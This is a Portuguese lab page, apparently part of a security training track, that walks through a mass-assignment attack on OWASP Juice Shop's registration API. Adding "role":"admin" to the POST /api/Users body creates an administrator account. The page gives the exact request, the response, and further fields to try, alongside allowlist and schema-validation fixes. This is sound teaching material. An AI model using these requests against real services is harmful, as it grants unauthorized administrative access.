---
sidebar_position: 6
title: "Missão 06 — Register Admin: você se promove"
sidebar_label: "🎯  Missão 06 · Register Admin"
description: "Sexto exercício do lab — mass assignment no POST /api/Users: adicionar role:admin ao body do registro e nascer administrador (CWE-915, OWASP A01/API3 BOPLA) — a falha de escrita que nenhum formulário mostra"
---

import Tabs from '@theme/Tabs';
import TabItem from '@theme/TabItem';

# Missão 06 — Register Admin: você se promove

:::note Origem do conteúdo
Exercício prático — o formulário de registro não mostra o campo `role`, mas o backend aceita qualquer campo do modelo. Um campo a mais no JSON e seu usuário nasce **admin**.
:::

## Objetivo

Criar uma conta com privilégio administrativo **sem que o formulário ofereça essa opção** — injetando o campo `role` direto no body do request.

**Conceitos envolvidos:** mass assignment ([CWE-915](https://cwe.mitre.org/data/definitions/915.html)), OWASP Top 10 **A01 — Broken Access Control** / API Security **API3 — Broken Object Property Level Authorization**, allowlist de campos.

## A ideia em uma frase

O formulário só te dá e-mail, senha e pergunta de segurança — mas a API faz algo equivalente a `Users.create(req.body)`, aceitando **qualquer campo que o modelo tenha**, inclusive `role`. O frontend limita suas opções; o servidor, não.

## Passo a passo

1. Registre um usuário qualquer pelo formulário (`/#/register`)
2. Burp → **HTTP history** → filtre `Users` → `POST /api/Users/` → **Send to Repeater**
3. No body, troque o e-mail por um **novo** (evitar conflito) e adicione `"role":"admin"` ao JSON:

```json title="Body editado — um campo a mais que o formulário não tinha"
{
  "email": "voce2@teste.com",
  "password": "123456",
  "passwordRepeat": "123456",
  "securityQuestion": {"id": 2, "question": "Mother's birth date? (MM/DD/YY)"},
  "securityAnswer": "teste",
  "role": "admin"
}
```

4. **Send** → resposta `201 Created`:

```json title="O servidor criou — e até atribuiu a foto de admin"
{
  "status": "success",
  "data": {
    "id": 28,
    "email": "voce2@teste.com",
    "role": "admin",
    "profileImage": "defaultAdmin.png"
  }
}
```

5. **Prove:** login com esse usuário → `/#/administration` abre → desafio **Admin Registration** resolvido ✓

## Por que funciona

O backend recebe o JSON e passa direto para o ORM:

```ts title="Padrão vulnerável — o body inteiro vira registro"
User.create(req.body)   // aceita TODOS os campos do modelo, inclusive role
```

O correto seria selecionar só o que o registro deveria ter:

```ts title="✅ Allowlist — só os campos esperados entram"
const { email, password, securityAnswer } = req.body;
User.create({ email, password, securityAnswer });   // role sempre o default
```

<Tabs>
  <TabItem value="exploracao" label="🔬 Exploração — variações" default>

```json title="Outros campos para testar no mesmo body"
"deluxeToken": "qualquer-coisa"     ← vira membro deluxe?
"isActive": true / false            ← ativa/desativa contas
"username": "h4ck3r"                ← campos ocultos do modelo
```

Mesma família que você já viu: `UserId` em feedback forjado e `BasketId` em cesta alheia — **propriedades que o servidor não deveria aceitar do cliente**.

  </TabItem>
  <TabItem value="defesa" label="🛡️ Defesa — como corrige">

- **Allowlist de campos** por endpoint — nunca passar `req.body` inteiro ao modelo (causa raiz)
- Schemas de validação (Joi/Zod/validator) que **rejeitam campos desconhecidos**
- `role`/privilégios só mudam por **endpoint administrativo separado**, com autorização real
- SAST/regra de API: `Model.create(req.body)` sem filtro é red flag que o Semgrep pega

```ts title="Defesa em código — allowlist explícita"
const { email, password, securityAnswer } = req.body;
User.create({ email, password, securityAnswer });
```

  </TabItem>
</Tabs>

## Conexão com a trilha

- É **A01 Broken Access Control** na escrita — gêmeo do IDOR da Missão 02 (lá você lia o que não devia; aqui você **escreve** o que não devia)
- Na OWASP API Security, é **API3 BOPLA** — *Broken Object Property Level Authorization*: a API deixa você escrever propriedades que não deveria
- Conecta com [Desenvolvimento Seguro](/docs/foundation/politicas-e-praticas-de-seguranca/desenvolvimento-seguro): validação de schema é diretriz de entrada

## O que anotar depois

- [ ] Mass assignment × IDOR — mesma raiz (confiar no cliente), direções diferentes
- [ ] Por que `Model.create(req.body)` é red flag — e o que é uma allowlist de campos
- [ ] Onde mais testar: todo POST/PUT aceitando JSON pode ter campo escondido (role, isAdmin, price, balance)
- [ ] Diff do que o formulário manda × o que a API aceita — o "mapa de campos secretos"

## Referências oficiais

- [CWE-915 — Improperly Controlled Modification of Dynamically-Determined Object Attributes](https://cwe.mitre.org/data/definitions/915.html)
- [OWASP API Security — API3 Broken Object Property Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/)
- [OWASP Top 10 — A01 Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
- [Pwning the Juice Shop — soluções](https://pwning.owasp-juice.shop/companion-guide/latest/appendix/solutions.html)
